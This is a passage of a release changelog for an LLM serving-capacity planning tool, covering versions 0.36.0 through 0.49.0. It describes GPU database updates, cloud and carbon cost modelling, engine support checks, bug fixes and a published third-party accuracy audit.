    - The GPU is resolved from the driver name and memory through the same matching `--hardware auto` uses; an ambiguous name matches nothing.
    - The number carries a new provenance class, `contributed` (mark `*`), ranked below `extrapolated`. It lists the contribution ids and the engine/driver clusters, plus a warning saying it is unverified.
    - This project's own measured row still wins on the reference rig.
  - **`bench` change:** results now record GPU memory, so a model sold in several capacities can be told apart.
  - New command, so the README headline is now 15 commands.

### Fixed
- **The README command-count guard missed command groups.** `test_repo_conventions` counted only `app.registered_commands`, so a Typer sub-app could ship with no README section and no failing test. It now counts `registered_groups` too.
- **`bench` swallowed every NVML error silently** when collecting the environment. It now logs why the GPU fields are empty.
- Contribution validation rejects malformed encodings, excessively nested JSON, invalid measurements and fingerprints, inconsistent statistics, and unknown or unapplied quantization labels. Invalid quarantine files warn and are skipped.
- Approximate registry matches cannot borrow another model's contribution as an exact measurement. An explicitly named custom model can still use its own exact contribution.

## [0.49.0] - 2026-10-04

### Added
- **A prefill/decode disaggregation advisory on candidates that sit where the published sources say it is worth considering.** The planner does not model disaggregation, and the roadmap rejected that (D2): no closed-form prefill:decode ratio exists, and vLLM's own docs state "Disaggregated prefill DOES NOT improve throughput". So the advisory predicts nothing. It says when a plan is in the region, quotes the sources, and gives context from the plan.
  - **The region:** each condition maps to a sentence in a source re-read on 2026-10-01.
    - Both TTFT and TPOT are gated. DistServe (OSDI 2024, arXiv:2401.09670) says existing systems "have to prioritize one latency over the other, or over-provision compute resources to meet both"; vLLM's docs list tuning TTFT and ITL separately and controlling tail ITL as the uses.
    - Serving is online. DistServe Sec. 7 says chunked prefill "may be preferred" for throughput-optimized offline work.
    - The fleet has more than one GPU.
    - The engine's docs document the feature: vLLM v0.30.0 and SGLang v0.5.20 do; TGI v3.3.7 and Ollama do not.
  - **The text:** it states that no speedup is predicted, that the feature is experimental, and that chunked prefill (`--max-num-batched-tokens`) targets the same problem. It gives the plan's prefill share of modeled request service time, including session-limited TTFT, and the GPU's interconnect bandwidth, and quotes DistServe that with "only a few or even a single GPU" the design space "is significantly limited".
  - **Where it shows up:** the candidate field `disaggregation_advisory`, an Advisory panel in the Rich output, and the MCP summary. The field is empty outside the region, so plans are otherwise unchanged.

## [0.48.0] - 2026-10-04

### Added
- **`plan --cloud aws|azure` prices the fleet at hyperscaler on-demand list prices, and so does the MCP `plan` tool.** The bundled datacenter prices are marketplace rates, roughly 4-5x below what AWS and Azure bill on demand, and the `hyperscaler-on-demand` price basis existed with nothing to price it. Both clouds publish list prices without credentials:
  - **Snapshot:** `planner/data/cloud_prices.json`, built by `scripts/build_cloud_prices.py`. It holds 20 AWS and 11 Azure offers.
    - Prices come from the AWS EC2 price list for us-east-1 (streamed, never written to disk) and the Azure Retail Prices API for eastus. They are Linux, on-demand and shared tenancy, with no spot, low-priority, capacity blocks or reservations.
    - Each offer's GPU model comes from the cloud's own instance or VM-series page, which must name the part.
    - GPU count and memory come from AWS's price list columns and from the Accelerators table on each Azure series page. They are checked against the hardware DB: memory that does not match is a build error.
  - **Excluded, with reasons:**
    - Azure NCads H100 v5 (an H100 NVL 94GB) and NC A100 v4 (an A100 PCIe), which are different cards from the DB entries.
    - AWS p5e/p5en (capacity blocks only in us-east-1).
    - Fractional-GPU VM sizes.
    - Azure H200 and MI300X, which have no Linux on-demand price in eastus.
  - **Whole instances:** for N replicas of g GPUs, the bill is the cheapest `ceil(N / floor(gpus / g))` instances of one size, each billed in full. A TP/PP group that no instance holds is refused at the budget gate with the largest size named, and the warning counts GPUs that are billed but idle. Example: one H100 for an 8B is $1,800/mo at the marketplace rate, $4,954 on AWS (a 1-GPU p5.4xlarge), and $70,790 on Azure, which sells the H100 only in an 8-GPU VM.
  - **Stated, not silent:**
    - A GPU the cloud does not sell is refused with "no aws on-demand instance carries X".
    - `--cloud` together with `--gpu-price-per-hour` is refused, because those are two prices for one GPU.
    - The snapshot is flagged stale after 90 days.
    - Each candidate carries `cloud_offer`. `--fleet` and `--report` forward the flag.
  - Without the flag, plans are unchanged.

## [0.47.0] - 2026-10-04

### Added
- **Multi-turn session residency: `plan --think-time SECONDS --session-turns T`, and on the MCP `plan` tool.** A prefix-cache hit on a conversation's next turn needs that conversation's KV to still be resident when the user returns. The planner took `--prefix-cache-hit-rate` as given whatever the fleet could hold, and the concurrency ceiling counts only decoding sequences, never conversations idling between turns.
  - **The model:** by Little's law the fleet holds `request_rate x (T-1)/T x think_time` idle conversations, each with its reusable prefix (prompt + visible output; chat templates drop hidden reasoning from the history).
    - With continuous batching, a config can retain what its KV pool has left after the running batch, in GB, so SWA/MLA shapes count. vLLM keeps finished requests' blocks as evictable cache.
    - Ollama keeps one conversation per replica slot.
    - Retention = min(1, capacity / idle conversations). The effective hit rate = stated x retention.
  - **Applied, not just warned:** TTFT and p95 come from the effective rate per (replicas x batch) inside the search, so more replicas or a smaller batch that hold more conversations can win. Example: an 8B at 2 req/s with 4k prompts and 60 s between turns has 108 idle conversations. One RTX 4090's free KV holds 19.2 of them (9.875 GiB free / 0.516 GiB per 4,224-token prefix), so a stated 90% hit rate becomes 16% and TTFT goes from 100ms to 837ms.
  - **Stated assumptions:** session-affinity routing, and eviction that keeps idle conversations at random relative to when they return. A stated rate above the limit cannot be explained by retention.
  - **Refused, not ignored:** one flag without the other, `--session-turns` below 2, a non-positive think time, or session flags without a hit rate to limit.
  - **New candidate fields:** `prefix_cache_hit_rate_effective`, `session_idle_conversations`, `session_capacity_conversations` and `session_retention`. `--fleet` and `--report` forward the flags.
  - **Off by default:** without the flags, plans are byte-identical.

### Fixed
- A session-residency TTFT failure now reports the achievable TTFT gate instead of attributing it to p95 latency.

## [0.46.1] - 2026-10-04

### Fixed
- **The README now states what the planner itself reads, next to the "~204,000 measurements" claim.** That figure counts the research program. Read beside the planner, it implied the throughput predictions rest on all of it, when the planner's throughput table is 23 FP16 rows from one GPU (9 of them on serving engines).
  - A table under the introduction gives the real size and shape of every bundled table: throughput, quantization multipliers, quality (n=20 per cell), safety, latency service times, and the third-party audit. It also quotes the limitations the data records about itself.
  - The table is generated by `scripts/corpus_shape.py` from the bundled data (`--write` / `--check`), not typed. The script recomputes every figure from the lookups and fails if the coverage record in `fitted_models.json` `_provenance` disagrees, so neither the README nor that record can go stale quietly.
  - The other mention of the figure, under "What the research decided", now points back to the table.

- **`bench --json` keeps JSON on stdout and sends benchmark status to stderr.** NVML memory reads use the supported attribute and retain their regression coverage.

### Changed
- Hosted CI now checks locked dependencies, branch and critical-module coverage, numerical properties and mutations, candidate wheel/sdist installation across platforms, CPU serving, consumer-action failures, and actual Docker MCP calls. Release publishing validates and attests the same distribution files it uploads using OIDC.
- Updated development tools to Twine 7 and mypy 2, and the observability Plotly requirement to 7.1.
- These hosted checks qualify CPU and packaging paths; GPU execution and planner calibration are not established by this release.

## [0.46.0] - 2026-10-01

### Added
- **`workload --from-metrics` reads a window, KV-cache pressure and GPU utilisation.**
  - **Window:** `--interval SECONDS` with a live URL scrapes twice and times the real gap with a monotonic clock. With two saved scrapes (`--from-metrics` twice), the interval is recorded "as stated". Counters and histograms are differenced per series, so:
    - `request_rate` is now measured (vLLM `request_success_total`, SGLang `num_requests_total`) instead of always absent.
    - Token means, variance and cache hit rate describe the window, not the engine's lifetime.
    - A series first seen in the second scrape counts from zero. A counter that went down (an engine restart) is an error.
  - **KV-cache pressure:** new fields `kv_cache_usage`, `swa_kv_usage` and `mamba_state_usage` (instantaneous fractions 0-1).
    - vLLM `kv_cache_usage_perc` is a 0-1 fraction despite the name ("1 means 100 percent usage" in its source). The fullest engine is reported.
    - SGLang reports `token_usage` (its fullest pool). The SWA and Mamba gauges are reported only when non-zero, because SGLang registers them for every model.
  - **Utilisation:** new fields `achieved_tflops`, `achieved_bandwidth_gbps`, `mfu` and `mbu`. They are read from the engines' `estimated_flops/read_bytes/write_bytes_per_gpu_total` counters over the window and averaged across GPU series. MFU and MBU are measured against the `--hardware` card's dense FP16 peak and bandwidth.
    - They are labeled estimated, because the counts come from the engine's analytical model.
    - The MFU note says an FP8/INT8 path has a higher peak.
    - Missing counters produce a note to start the server with `--enable-mfu-metrics`.
  - **SGLang token lengths:** SGLang profiles now get prompt and output lengths from `prompt_tokens_histogram` and `generation_tokens_histogram`.
  - **Sources:** all names were read from vLLM v0.30.0 and SGLang v0.5.20 source.

### Fixed
- **The vLLM prefix-cache hit rate was never read from a real endpoint.** vLLM declares `Counter("vllm:prefix_cache_hits")`, and prometheus_client exposes a Counter as `<name>_total`. The reader used the declared name, so it matched nothing, and the field came out absent on every real scrape. The hand-typed test fixture used the same wrong name, which is why no test caught it.
  - Both names now carry the suffix, verified against prometheus_client 0.26.0.
  - The fixture is corrected.
  - A structural test requires every counter the reader uses to end in `_total`.
  - The new fixtures are generated by prometheus_client itself from the engines' declared names (`scripts/make_engine_metrics_fixtures.py`, deterministic).

## [0.45.0] - 2026-10-01

### Added
- **Operational carbon per token: `plan --grid-region` / `--carbon-intensity`, and on the MCP `plan` tool.** The planner already modelled energy, but not emissions.
  - **What it reports:** gCO2e per 1M tokens and kg per month. That is the same board-power energy times the grid's carbon intensity, and it is replica-invariant per token. An 8B at 2 req/s on an H100 comes to 60 gCO2e per 1M tokens on the US grid and 6.5 on France's.
  - **Source:**
    - `planner/data/carbon_intensity.json` holds Our World in Data's `carbon_intensity_elec`, which is Ember's annual-average lifecycle gCO2e/kWh (CC BY 4.0).
    - It is read at pinned OWID commit `7e387a1` (2026-04-27): 212 countries, each with its own latest year (90 at 2025, 105 at 2024).
    - Regenerate it with `scripts/build_carbon_data.py --write`. `--check` confirms that a rebuild at the recorded commit is identical.
    - The builder validates ranges, required provenance, anchor grids and ASCII, and fails loudly.
    - CodeCarbon's copy of the same column was considered and not used: it stops at 2023 and is second-hand.
  - **Excluded, not shipped:** the Central African Republic's source value is 0 gCO2e/kWh for a 100% hydro grid. A lifecycle intensity is never zero, so the value is not the quantity the column defines. It is recorded with that reason, and asking for the region says why.
  - **Labeled for what it is:**
    - It is the SCI v1.1 operational term only (O = E x I). Embodied emissions (M) are not modelled, so it is not a full SCI score.
    - E is board TDP x 0.85, with no host or datacenter PUE, so it is a lower bound.
    - An unknown TDP gives unknown carbon (null), never zero.
    - A region figure more than 2 years old is flagged stale with its year. Western Sahara's latest is 2009.
    - `--carbon-intensity` takes your own figure, for example a marginal or hourly value from your provider.
  - **Where it shows up:** Candidates carry `co2e_g_per_1m_tok`, `co2e_kg_month` and `carbon_basis` (region, year, source, license, commit). `--report` includes it, and its reproduce command carries the flag. The README credits Ember and OWID.

## [0.44.0] - 2026-10-01

### Added
- **`plan --mode batch` plans an offline backlog instead of online serving.** Nobody waits on a nightly summarisation job or an embedding backfill, yet the planner still gated every plan on a p95 SLO with 70% utilisation headroom. That forced small batches and extra replicas, and the job paid for latency no one reads. In batch mode:
  - The latency gate is dropped.
  - Each unit runs the batch size that maximises its throughput (the smallest such B, so it holds the least KV).
  - N is the fewest units that drain `--request-rate` at full utilisation.
  - Results rank by $/1M tokens.
  - Example: an 8B at 2 req/s on an H100 goes from $0.66/1M (Ollama Q2_K, the cheapest online pick) to $0.065/1M (vLLM AWQ at batch 267) on the same one GPU. That throughput is a roofline estimate and is labeled as one.
  - **Refused, not ignored:** `--latency-slo`, `--ttft-slo` or `--tpot-slo` with batch mode is an error on the CLI, in `run_plan` and in the MCP `plan` tool.
  - The candidate's `p95_latency_ms` is service time with no queue wait. A warning says so, and says that `--workload` variance and utilisation headroom do not apply.
  - `--pareto` trades $/1M tokens against quality.
  - `--fleet` sizes each GPU type in batch mode.
  - `--report` states the mode, and its reproduce command includes `--mode batch`.
  - Every candidate carries `mode`, in JSON and in the MCP summary.
  - The online default is unchanged, byte for byte.
- `--latency-slo` (and the MCP `latency_slo_ms`) now defaults to unset, which means 5000 ms online. This lets batch mode tell an explicit latency target from the default. The replica ceiling of 16 is now the named constant `MAX_REPLICAS`.

## [0.43.2] - 2026-10-01

### Fixed
- **`bench` and `measure` could benchmark a server that was not the named engine.** Each adapter's health check accepted any 200: vLLM on `/health` or `/v1/models`, TGI and SGLang on `/health`, Ollama on `/`. A generic web app on :8000 therefore passed as vLLM, and its numbers would have been filed under vLLM. The health check now requires the engine to identify itself, using endpoints read from engine source: vLLM `/version` (v0.30.0), TGI `/info` (v3.3.7), SGLang `/server_info` or `/get_server_info` (v0.5.20), and Ollama's root banner (v0.34.4). Anything else is refused with "a service answers at URL but did not identify as ENGINE", before the first request.
- **A version probe no longer passes a JSON body without a version.** vLLM's `get_version` fell back to the whole response body when no `version` key was present, so any JSON 200 read as a vLLM version. SGLang's crashed on a non-JSON 200. All four adapters now share one probe that returns a version only from a 200 JSON object carrying a non-empty `version`, and it logs why when it returns none instead of silently swallowing the error.

## [0.43.1] - 2026-10-01

### Fixed
- **`measure` / `bench` on vLLM and TGI filed a wall-clock rate as a decode rate.**
  - The vLLM adapter divided completion tokens by the whole request time.
  - The TGI adapter did the same whenever `/generate` sent no `decode_time`.

  Both included prefill, so the rate understated decode more as prompts grew. `measure` writes that rate into the local corpus, where `plan` then reports it as a `measured` decode rate. Both adapters now stream, the way the SGLang adapter has since 0.35.0:
  - TTFT is the first content token.
  - Decode is `(tokens - 1)` over the first-to-last token interval.
  - The token count comes from the server: vLLM's final usage chunk (`stream_options.include_usage`), or TGI's `details.generated_tokens` on the last `/generate_stream` event.

  The formats were read from source at vLLM v0.30.0 and TGI v3.3.7. TGI special tokens do not start the decode clock. A response without a server token count is a failed run, not an estimate. The shared timing now lives in `bench/backends/_streaming.py`, and the SGLang adapter uses it, byte-identical in behaviour. The vLLM and TGI `generate` methods previously had no tests.

## [0.43.0] - 2026-09-26

### Added
- **Unified-memory devices can be planned (P8.6 item 4): Apple Silicon, AMD Ryzen AI Max+ 395 (Strix Halo), and NVIDIA DGX Spark.** Their CPU and GPU share one pool, and the tempting reading, that the whole pool is VRAM, claims memory the OS and every other app also need. So:
  - `--unified-memory-fraction` (0-1], also on the MCP `plan` tool, states the share the GPU may use. It is **required, with no default**: how much the GPU may take is a platform setting and a user choice. A fraction on a discrete card is an error, not ignored, and it is refused with `--fleet`, since one fraction cannot describe a mix of GPU types.
  - The plan names the reserve ("the other 32 GB is left to the OS and other apps; that reserve is your figure"). It warns that one bandwidth figure serves the CPU and GPU together, so the decode roofline is an upper bound.
  - **15 devices, from vendor pages read 2026-09-26.**
    - **Apple:** every Apple Silicon chip in a Mac sold today, split wherever bandwidth or memory differs by variant. That covers A18 Pro, M4 8/10-core GPU, M5 8/10-core GPU, M6 (153 GB/s at 16 GB, 170 GB/s at 24/32 GB), M5 Pro 16/20-core, M5 Max 32-core (36 GB, 460 GB/s) and 40-core (48/64/128 GB, 614 GB/s), and M5 Ultra 64/80-core (1.2 TB/s).
    - **AMD:** Ryzen AI Max+ 395, 128 GB and 256 GB/s.
    - **NVIDIA:** DGX Spark, 128 GB and 273 GB/s.
    - Each entry lists every memory configuration sold. A named plan uses the largest and says so, and `--gpu-vram-gb` corrects it.
  - **Nulls stay null:**
    - Apple publishes no GPU TFLOPS and no chip power (only whole-system figures).
    - AMD's "60 FP16 TFLOPS" is unlabeled dense/sparse.
    - NVIDIA gives only "1 PFLOP FP4" with sparsity.
    - Apple sells configured Macs, not chips, so no per-device price exists.
  - **Platforms:** Apple Silicon plans against the macOS engine row, where vLLM is CPU-only and so refused, and Ollama serves through Metal. Strix Halo follows the ROCm row (vLLM lists gfx1151; SGLang and TGI document Instinct only). DGX Spark follows the CUDA row. `--platform` other than macos with an Apple chip is an error.
- **`--hardware auto` on a Mac** matches the chip and its **installed** memory to the variant sold in that configuration (a 64 GB M5 Max can only be the 40-core part), and plans on the installed memory rather than the largest. A size no variant is sold in matches nothing rather than a guess. `doctor` reports a matched Mac as plannable.

### Fixed
- **`scripts/build_hardware_data.py` could not regenerate the dataset after a schema change.** It imported `chimeraforge.planner`, whose import loads `hardware.json`, so a new required field made the regenerator crash on the file it exists to regenerate. It now loads `constants.py` by path.

## [0.42.0] - 2026-09-26

### Fixed
- **`plan --hardware auto` and unlisted cards never worked from the CLI.** Since 0.34.0 the command's own guard ran before the resolver and refused any name not in the database. That included `auto`, and an unlisted card fully described with `--gpu-vram-gb`/`--gpu-bandwidth-gbps`, the headline feature of that release. The library and MCP paths worked, and every test called `run_plan` directly, so nothing caught it. Both now reach the resolver, whose errors are actionable. A card with no figures is still refused. CLI-level tests fail on the old guard.

### Changed
- **`--hardware auto` detects any vendor, through `doctor`'s probes.** It read NVIDIA only (pynvml / nvidia-smi). It now uses the same per-vendor detection as `doctor`: AMD via amd-smi or rocm-smi, Intel via xpu-smi, and any vendor on Windows via CIM plus the registry.
  - The primary device is the discrete GPU, never an integrated adapter's shared-memory aperture.
  - An unlisted card keeps its detected vendor, so the engine-support gate still applies to it.
  - When the tool reports bandwidth (amd-smi's `max_bandwidth`), that is used and labelled as the tool's figure.
  - A unified-memory device (Apple Silicon) is refused by name rather than planned with its shared pool treated as VRAM.
  - With no GPU found, the error points at `chimeraforge doctor`.
- **`--platform` defaults to this machine's OS under `--hardware auto`.** It stays `linux` for a named card, and an explicit `--platform` always wins. `auto` plans the machine it runs on, and this OS is the one fact the planner can see: on Windows, auto no longer offers vLLM.
- `doctor` suggests `--hardware auto` for every matched vendor. The old suggestion told non-NVIDIA users auto would not work.

## [0.41.0] - 2026-09-26

### Changed
- **`plan` offers an engine only where that engine's own docs say it runs.** Until now it offered every engine on every GPU. The new `--platform linux|windows|wsl2|macos` flag (default `linux`, and in the MCP `plan` tool) names the deployment OS; together with the GPU's vendor it selects the row of the 0.40.0 engine-support matrix. Only a documented statement causes a refusal, and each refusal cites the doc at its pinned release:
  - vLLM on native Windows ("vLLM does not support Windows natively").
  - SGLang or TGI on a consumer Radeon card, since their ROCm docs cover Instinct only.
  - TGI on Intel Arc, since it documents Data Center GPU Max only.
  - Ollama in WSL2 on a non-NVIDIA card, since its WSL route is documented through the NVIDIA container toolkit.
  - vLLM on a Mac GPU, since it runs CPU-only there.
  - Documented quant gaps: vLLM AWQ/GPTQ on AMD ("AMD GPU no" in its hardware table), vLLM FP8 on Intel, and TGI AWQ on ROCm.

  Refusals appear in the trace as a new `platform` gate.

  Silence is not a verdict. An engine whose docs never mention a platform, like SGLang or TGI on native Windows, is kept with a warning that the configuration is unverified. So is a quant the engine's own pages disagree on, like SGLang GPTQ on AMD. TGI's archived, maintenance-mode status is stated on every TGI candidate. A user-supplied card has no known vendor, so no row applies: nothing is refused, and every candidate says engine support was not checked.

  **Behaviour change:** plans for consumer Radeon cards, Intel Arc cards and `--platform windows` now offer fewer engines than before, which is the point.

### Added
- **Vendor and product line on every GPU** (`vendor`, `product_line` in `data/hardware.json`, e.g. `amd`/`instinct` vs `amd`/`radeon`). They are derived from the vendor's product naming by one rule in `scripts/build_hardware_data.py` and validated against a closed vocabulary; an unrecognised name fails the build.
- **Each plan candidate carries the matrix row it was checked against** (`platform`, e.g. `linux-rocm`). The MCP response reports the `platform` that was planned, and the Rich output names it.

## [0.40.0] - 2026-09-26

### Added
- **A per-platform serving-engine support matrix, read from each engine's own docs.** The planner has offered every engine on every GPU. `data/engine_support.json` now records, for vLLM v0.30.0, SGLang v0.5.20, TGI v3.3.7 and Ollama v0.34.4, whether each is supported, experimental, unsupported or not documented on seven platforms: linux-cuda, linux-rocm, linux-xpu, windows-native, windows-wsl2, macos-apple-silicon and cpu.
  - Every claim carries a verbatim quote and a URL pinned to the engine's release tag. Where a doc was silent, the cell is `not documented`, not a guess.
  - A reviewed, machine-readable `scope` narrows claims such as `instinct-only`.
  - Findings:
    - vLLM does not run natively on Windows; it runs under WSL2.
    - vLLM's ROCm docs list consumer RDNA3/RDNA4 (gfx1100/1101, gfx1200/1201). SGLang and TGI document Instinct only.
    - Ollama is the only engine documenting native Windows AMD support.
    - vLLM on a Mac is experimental and CPU-only.
    - TGI's repository is archived and in maintenance mode.
  - `scripts/build_engine_support.py` rebuilds it and fails on any claim that is unquoted, not pinned to its tag, or attached to silence. The loader warns once the snapshot is more than 90 days old.
- **`doctor` shows the matrix row for the detected platform.** On Windows with WSL installed it shows both the native and WSL2 rows, and its JSON carries every quote and source URL. `plan` does not enforce the matrix yet; that is the next step.

### Fixed
- **The sdist's test suite could not find its own inputs.** `MANIFEST.in` did not ship `corpora/` or `scripts/*.json` (0.37.0), or `tests/**/*.csv` and `*.md` (0.39.0). So `test_validation_corpus`, the audit band gate in `test_accuracy` and `test_doctor` failed from an unpacked sdist. They are included now. A test checks the manifest against every fixture, corpus file and script dataset, and 108 affected tests pass from a freshly built sdist.

## [0.39.0] - 2026-09-26

### Added
- **`chimeraforge doctor`: a read-only check of the local GPU platform, per vendor.** This is the first step of per-platform support: check first, then fix. Each vendor's own tool detects the hardware, and each probe names the tool it used; a missing tool is reported as a finding, not an error. Every device then gets a planner status:
  - `matched`: a database entry, and the flag to plan it with. `--hardware auto` reads NVIDIA only today, so other vendors get the entry name to pass.
  - `supply-figures`: the `--gpu-*` flags it needs.
  - `not-representable`: unified memory, not modelled yet.

  Local serving engines are probed on the URLs `bench` uses. Nothing is changed. `check` stays reserved for plan drift detection.
- **Windows reads VRAM correctly.** `Win32_VideoController.AdapterRAM` is a uint32. On the dev machine it reports a 12 GB RTX 4080 as 4,293,918,720 bytes, while the driver's `qwMemorySize` in the display-class registry key holds the real 12,878,610,432. The doctor reads the QWORD. An adapter at the cap with no QWORD is reported as unknown VRAM, not 4 GB. An integrated GPU's `AdapterRAM` is labelled a shared-memory aperture and never offered as a `--gpu-vram-gb` value.
- **An engine counts as running only when it identifies itself.** On the dev machine, a generic uvicorn app on :8000 answered `/health` with 200, and the vLLM adapter's health check read that as "vLLM is running". The doctor now requires a version from the engine's own version endpoint. A port that merely answers is reported as exactly that.
- **CUDA version from NVML, with the header as a fallback.** The fallback parses both header spellings, because current drivers print `CUDA UMD Version:`, not `CUDA Version:`.
- **AMD, Apple Silicon and Intel paths**, each golden-tested against real captures whose sources and licenses are listed in `tests/fixtures/doctor/SOURCES.md`:
  - **amd-smi** handles both JSON shapes: a list before ROCm 7.0, `{"gpu_data": [...]}` from 7.0. It reads the tool's own `vram.max_bandwidth`, so an unlisted AMD card gets a real `--gpu-bandwidth-gbps`, and it skips the permission banner printed without render-group access.
  - **rocm-smi** is the fallback. Its board strings are reported as given, and its exit code is not trusted: it exits 0 with "No JSON data to report".
  - **Apple Silicon** is detected via `system_profiler` and reported as unified memory, `not-representable` until that device class lands.
  - **Intel `xpu-smi`** takes memory from the per-device query, and its PCI-ID names (`Intel(R) Graphics [0xe211]`) are not guessed into a product.
  - **WSL** is detected from `WSL` in `/proc/sys/kernel/osrelease`, on Microsoft staff's advice that "microsoft" alone appears in non-WSL kernels.

## [0.38.1] - 2026-09-25

### Fixed
- **Unlisted-card planning (0.34.0) returned the reference laptop's numbers, labelled `measured`.** The engine resolved `--gpu-*` overrides and unlisted cards into a correct `GPUSpec`, then passed only its name onward, and every throughput/latency model re-looked the card up with `get_gpu(name)`.
  - **For an unlisted card**, that lookup found nothing and fell back to the reference rig. An "RTX 6090 48GB" described at 1,300 GB/s and one at 2,600 GB/s both planned at **146.3 tok/s**, the RTX 4080 Laptop's own corpus row, with provenance `measured`. TTFT was **0.0 ms** despite `--gpu-fp16-tflops 200`. This is the silent default 0.34.0's changelog said it had closed.
  - **For a listed card**, an override was warned about as in force and then ignored: `--gpu-bandwidth-gbps 504` on an RTX 4090 left throughput at 341.4 tok/s.

  Models now take the resolved spec (`hardware.as_spec` accepts a `GPUSpec` or a name), and the engine passes the one it resolved. The reference card with any figure overridden is no longer treated as the measured rig: equality, not name. Pinned by the property the roadmap stated for P8.6 and nothing tested: a card described by another card's published figures plans identically to it, and different figures plan differently.

## [0.38.0] - 2026-09-25

### Added
- **The 2026 parts are in the GPU database (35 GPUs, up from 22).**
  - NVIDIA RTX PRO 6000 Blackwell: Workstation, Max-Q and Server Editions.
  - AMD Instinct MI325X, MI350X, MI355X and MI455X.
  - Intel Arc Pro B60 and B65.
  - AMD RDNA4: RX 9070, RX 9070 XT and RX 9060 XT, plus the Radeon AI PRO R9700.

  Every figure was read from the vendor's page, datasheet or press release, with per-field sources where they differ. Four parts were re-checked independently against the live source. Units printed in TB/s or PFLOPs are converted, and nothing is derived beyond that. MI325X's dense FP16 (1307.4) matches MI300X's (1307.0), the same CDNA3 compute, which confirms the dense column was read. MI430X is excluded on purpose: AMD says it is "expected to be available in 2027".
- **An unlabeled headline is not halved into a dense figure.** NVIDIA prints "FP16 Tensor 1 PFLOP" for the RTX PRO 6000 Server Edition without saying dense or sparse. The datasheet omits the figure, and the architecture whitepaper covers only the workstation cards. So the field is null with `tflops_basis: unlabeled-by-vendor`, and the build fails if a null and a numeric basis ever disagree. Intel publishes no FP16 matrix figure for the Arc Pro parts (`not-published`), and no FP8 figure, so FP8 is refused there rather than assumed.
- **Consumer RDNA4 prices** are AMD's published SEP amortised over `AMORTISATION_HOURS` (3 years of continuous use), a stated scenario. Parts with no vendor price stay unpriced. That covers the R9700 too, whose price appears only in press coverage.

### Fixed
- **A missing figure was read as zero, and zero is a value.** Since 0.34.0, a spec with no price, whether user-supplied or vendor-unpublished, priced every plan at **$0/month**, labelled `derived`, sorted first and inside any budget. A spec with no FP16 figure reported **TTFT 0.0 ms**. Both now mean unknown:
  - no price refuses at the budget gate with an actionable reason (`--gpu-price-per-hour`);
  - no FP16 figure reports TTFT as the memory-bound floor, labelled a lower bound with the decode compute ceiling not applied, and refuses a `--ttft-slo` it cannot verify.

  `list_hardware` (MCP) and `plan --list-hardware --json` emit `null` rather than `0.0`, and the table says "unknown".
- **Driver-name matching folds hyphens on both sides,** so `Max-Q` in a database key matches the driver's `Max-Q` and does not fall back to the plain Workstation entry.

## [0.37.0] - 2026-09-25

### Added
- **The audit has been run, and it is published.** `chimeraforge validate` shipped in 0.22.0 and had never been scored against a real measurement. `corpora/` now holds 17 per-GPU matrices (42 cells) built from 8 published third-party benchmark sources. Every cell carries a URL, a verbatim quote and a capture date. Every consulted source is listed, including the 11 that yielded nothing, each with its reason, and the list is fingerprinted into each matrix. `corpora/exclusions.json` gives the rule that removed each of the 36 excluded raw cells. The other 67 merge into the 42 audit cells, since one run's prefill and decode figures form a single cell. The matrices, bands and source list were committed before the audit first ran. Write-up: [TR147](outputs/publish_ready/reports/Technical_Report_147.md). Scorecard: `corpora/SCORECARD.md`.
- **What it found.** On fully specified cells, roofline decode is inside +-25% only 13% of the time, with a median absolute error of 35.9% and a GMFE of 1.63x (n=15). The headline bias of -26.8% hides two populations with opposite signs:
  - **HBM datacenter parts** are over-predicted by a median of **+57.8%**, up to +206% on a B200. llama.cpp measures 200-308 tok/s across A100/H100/H200/B200/MI300X, while the roofline scales with bandwidth.
  - **GDDR consumer cards** are under-predicted by a median of **-35.9%**.
  - TTFT runs the other way on each class.

  The errors are published, not corrected. Fitting a fix to 15 cells would be fitting noise.
- **`scripts/build_validation_corpus.py`** (`--check` / `--write` / `--audit`) applies seven inclusion rules by code, not by hand. They were fixed before any error was computed: single GPU; batch 1; a stated metric definition; the GPU variant must match the planner entry (PCIe cells are not scored against SXM figures); CUDA/ROCm llama.cpp only; default engine config; and one source per cell. It validates every source run with the loader's own rules, including runs later superseded by rule 7, so a bad record cannot hide in a dropped duplicate.
- **Regression gates.** The published scorecard must re-derive from its own committed per-GPU JSON, with no planner, network or GPU, and must match a fresh audit against today's planner, so a stale audit fails CI. The TR147 headline bands are typed into `test_accuracy.py`, so widening them takes a reviewed edit rather than a regenerated file.

### Fixed
- **The audit was sizing a fleet.** It predicted at 1 req/s, so a cell with 512 output tokens needed 512 tok/s of capacity, and a 70B that fits an 80 GB card was skipped as "gated out". It now predicts at a negligible rate, so only gates that describe the cell itself can bind.
- **A refused cell now names the gate that refused it** (e.g. `vram: 16.7GB/GPU > 16GB`). When a published source ran that configuration, the refusal is itself a finding.
- **The report said a positive error means "optimistic".** That is true for throughput and backwards for TTFT and latency, where a positive error means the planner predicted slower than measured.
- **`validate`'s audit loop moved from the CLI into `chimeraforge.validate.audit_cells`**, so the published corpus is scored by exactly the code path `chimeraforge validate` runs.

## [0.36.0] - 2026-09-25

### Changed
- **`validate --measurements` now requires sourced measurements (schema v2), and refuses bare numbers.** The audit shipped in 0.22.0 with a measurement schema of `{cell_key: {metric: float}}`: bare floats with nowhere to put a source, a date, or what the number actually measures. A published audit on that schema grades the planner against numbers nobody can trace. Every cell now states its evidence class (`own-rig-measured` / `third-party-measured`), a `source_url` (or, for an own-rig run, the recorded bench environment), a `captured_at` date, an explicit `underspecified` decision, and a definition for every metric. A v1 file is an error that names the schema, not an empty ingest. A previous v2 audit's JSON carries each cell's full sourced record, so a published audit re-derives from its own output with no network and no GPU.

### Fixed
- **Evidence classes were not a dimension at all.** A third-party figure (different silicon, driver and engine build) and an own-rig figure would have been averaged into one row. Evidence is now a scorecard dimension, and rows are never pooled across it.
- **A "tokens/sec" figure has no single meaning.** It can be per-request decode, end-to-end including prefill, or aggregate under concurrency, and scoring the wrong one against a decode prediction fabricates an error rate in either direction. The planner-comparable definitions are scored: decode, TTFT, prefill (converted to TTFT at the cell's own prompt length, and refused if measured at another), single-request end-to-end latency (against the planner's service time), and p95. End-to-end and aggregate rates are kept in the raw output with the reason they are not comparable. `ambiguous` does not load, and two measurements of one quantity are an error rather than a silent pick.
- **Nothing stopped the audit grading the planner against the TR corpus it was fitted on.** A third-party cell citing it is refused at load.
- **Underspecified sources** (engine version or serving flags missing) are published in the JSON and report with their errors, and kept out of every headline row.
- **Batched cells were compared to a single-stream prediction.** `MatrixCell.batch` was part of the key and otherwise ignored. A batch-B cell is now skipped with the reason.
